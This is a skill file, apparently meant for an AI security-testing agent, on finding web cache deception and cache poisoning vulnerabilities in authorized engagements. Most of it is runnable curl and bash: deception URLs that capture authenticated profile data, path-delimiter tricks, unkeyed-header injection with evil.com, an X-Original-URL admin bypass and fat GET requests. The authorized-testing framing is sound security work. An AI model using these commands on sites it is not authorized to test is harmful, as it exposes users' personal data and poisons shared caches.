---
name: cache-deception
description: "Invoke this skill when the task is finding Web Cache Deception or Web Cache Poisoning vulnerabilities on an authorized target: tricking a CDN or reverse proxy into caching an authenticated user's PII response and serving it to unauthenticated requesters, unkeyed header/parameter injection to poison cache entries containing sensitive data, fat GET attacks, and CDN-specific cache key manipulation. Bug bounty and authorized engagement use only."
---

# Web Cache Deception and Cache Poisoning

Under an **authorized** engagement, find vulnerabilities where a caching layer (CDN, reverse proxy, load balancer) can be tricked into storing and serving another user's authenticated response — including PII, session data, CSRF tokens, and account details — to unauthenticated attackers. These findings are often Critical in bug bounty programs because they expose real user data to anonymous requesters with no authentication required. Prove each finding with your own two test accounts — never serve real user data to yourself from the cache.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Triggering cache storage of your own account B's authenticated response, then fetching as unauthenticated account A | Serving cached responses containing real users' PII to yourself |
| Testing cache key exclusions with crafted request variants on your own sessions | Poisoning shared cache entries that could affect production traffic |
| Checking `Cache-Control`, `Vary`, `X-Cache` headers on authenticated endpoints | Running volume tests to warm or purge the CDN cache |
| Demonstrating the attack chain end-to-end with two test accounts | Keeping poisoned cache entries live beyond evidence capture |

## Phase 1: Cache infrastructure identification

```bash
# Identify the caching layer
curl -sI "https://target.example.com/" | grep -i "x-cache\|cf-cache-status\|x-varnish\|age\|via\|x-cdn\|x-amz-cf"
# X-Cache: HIT/MISS → Varnish or CloudFront
# CF-Cache-Status: HIT/MISS → Cloudflare
# Via: 1.1 varnish → Varnish
# Age: <seconds> → cached response (Age > 0 means it came from cache)

# Determine cache TTL and what triggers caching
curl -sI "https://target.example.com/static/logo.png" | grep -i "cache-control\|age\|x-cache"
# Cache-Control: public, max-age=86400 → cached for static assets

# Confirm authenticated endpoints are NOT cached (baseline)
curl -sI "https://target.example.com/api/user/me" \
  -H "Cookie: session=<your-session>" | grep -i "cache-control\|x-cache\|age"
# Cache-Control: private, no-store → correctly not cached (good baseline)
# Cache-Control: public OR missing → potential issue
```

## Phase 2: Web Cache Deception attack

The core attack: trick the cache into storing an authenticated user's profile response under a URL that looks like a static asset.

**Step 1 — Map authenticated PII endpoints:**
```bash
# Which endpoints return PII?
curl -s "https://target.example.com/account/profile" -H "Cookie: session=<B_session>" | jq '{email,phone,address}'
curl -s "https://target.example.com/api/user/me" -H "Cookie: session=<B_session>" | jq '{email,phone,address}'
```

**Step 2 — Craft the cache deception URL:**
```bash
# Append a fake static path to the PII endpoint
# The app ignores the suffix and returns the real PII page
# The cache caches it because the URL looks like a static file

DECEPTION_URLS=(
  "https://target.example.com/account/profile/nonexistent.css"
  "https://target.example.com/account/profile/logo.png"
  "https://target.example.com/account/profile/style.js"
  "https://target.example.com/api/user/me/avatar.jpg"
  "https://target.example.com/account/settings/app.js"
  "https://target.example.com/dashboard/index.css"
)

for url in "${DECEPTION_URLS[@]}"; do
  echo "=== Testing: $url ==="
  # Fetch with victim session (B) — this populates the cache
  curl -s "$url" -H "Cookie: session=<B_session>" -o /dev/null -D - | grep -i "content-type\|cache-control\|x-cache\|age"
  sleep 1
  # Fetch WITHOUT any session — does the cache serve B's data?
  result=$(curl -s "$url" | jq -r '.email // .phone // .name // empty' 2>/dev/null)
  if [ -n "$result" ]; then
    echo "CACHE DECEPTION CONFIRMED: $url returned: $result"
  fi
done
```

**Step 3 — Document the cache behavior:**
```bash
# Check if the response was actually cached
curl -sI "https://target.example.com/account/profile/nonexistent.css" | grep -i "age\|x-cache"
# Age: 15 → cached 15 seconds ago
# X-Cache: HIT → served from cache (not the app)
```

## Phase 3: Path delimiter confusion

Different components in the stack may parse paths differently:

```bash
# Test path traversal variations that the cache keys differently from the app
VARIANTS=(
  "/account/profile%2Fnonexistent.css"    # URL-encoded slash
  "/account/profile;nonexistent.css"      # semicolon delimiter
  "/account/profile#nonexistent.css"      # fragment (sent to cache, stripped by app)
  "/account/profile?cb=nonexistent.css"   # cache-busting parameter
  "/account/profile/.css"                 # dot extension
  "/account%09/profile"                   # tab in path
)

for v in "${VARIANTS[@]}"; do
  echo "Testing: $v"
  curl -sI "https://target.example.com${v}" -H "Cookie: session=<B_session>" | grep -i "x-cache\|cache-control\|age"
done
```

## Phase 4: Unkeyed parameter and header injection (Cache Poisoning)

Different from cache deception — here we inject content into a cached response:

```bash
# Test for unkeyed query parameters that affect response content
# If ?callback= is reflected in response but NOT in the cache key → poisonable
curl -s "https://target.example.com/api/data?callback=evil" \
  -H "Cookie: session=<your-session>" | grep "evil"
# If "evil" appears in response → reflected parameter

# Check if the parameter is in the cache key
curl -sI "https://target.example.com/api/data?callback=evil" | grep -i "x-cache"
# Same cache key as /api/data → unkeyed (poisonable)

# Test unkeyed headers
curl -s "https://target.example.com/" \
  -H "X-Forwarded-Host: evil.com" \
  -H "Cookie: session=<your-session>" | grep "evil.com"
# If reflected in a link/redirect → cache poisoning via X-Forwarded-Host

# X-Forwarded-Scheme, X-Original-URL injection
curl -s "https://target.example.com/" \
  -H "X-Original-URL: /admin/users" \
  -H "Cookie: session=<your-session>" | head -20
```

## Phase 5: Fat GET attack

Some caches key on the URL but pass the request body to the app:

```bash
# Cache keys on GET /api/user/me, but app reads body parameter
curl -s -X GET "https://target.example.com/api/user/me" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=<your-session>" \
  -d '{"user_id": "<B_user_id>"}' | jq .
# If B's data returned → fat GET + cache deception combo
```

## Phase 6: Cloudflare / CDN-specific tests

```bash
# Cloudflare caches based on file extension by default
# Test these extensions: .jpg .jpeg .png .gif .webp .js .css .woff .woff2 .ttf .ico .svg

for ext in jpg png js css svg ico woff; do
  url="https://target.example.com/account/profile/test.$ext"
  cf_status=$(curl -sI "$url" -H "Cookie: session=<B_session>" | grep -i "cf-cache-status")
  echo "$ext → $cf_status"
done

# If CF-Cache-Status: HIT on /account/profile/test.js → Cloudflare cached the PII page
# Then fetch without cookie:
curl -s "https://target.example.com/account/profile/test.js" | jq '{email,phone,address}'
```

## Phase 7: Proof construction

```bash
# Full end-to-end proof with two test accounts:
# Account B = victim, Account A = attacker (unauthenticated)

# 1. Victim B visits the deception URL (simulate by fetching with B's session)
DECEPTION_URL="https://target.example.com/account/profile/logo.css"
curl -v "$DECEPTION_URL" -H "Cookie: session=<B_session>" 2>&1 | grep -E "< HTTP|< cache|< age|< x-cache"

# 2. Wait for cache to warm (1-2 seconds)
sleep 2

# 3. Attacker A fetches same URL without any session
curl -s "$DECEPTION_URL" -o proof_response.json
jq '{email, phone, name, address}' proof_response.json

# 4. Record: deception URL, B's email from cached response, Age header confirming cache hit
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl | Cache header inspection, deception URL testing | Always available |
| Param Miner (Burp) | Automated unkeyed parameter/header discovery | Burp extension |
| nuclei | Cache-related misconfiguration templates | `nuclei -t misconfiguration/` |
| httpx | Bulk URL cache-control header check | Available in image |

## Completion self-check

- [ ] Caching layer was identified (Cloudflare, Varnish, Nginx, CDN) and its static-asset extension list was noted.
- [ ] All PII-returning authenticated endpoints were tested with static-extension suffix variants.
- [ ] Path delimiter confusion variants were tested (encoded slash, semicolon, fragment).
- [ ] Unkeyed query parameters were tested on PII endpoints.
- [ ] Unkeyed request headers (X-Forwarded-Host, X-Original-URL) were tested for reflection.
- [ ] Full end-to-end proof was constructed: victim session → cache warm → unauthenticated access.
- [ ] Age and X-Cache headers were recorded as evidence of cache hit.
- [ ] No real user data was served; both sessions were your own test accounts.
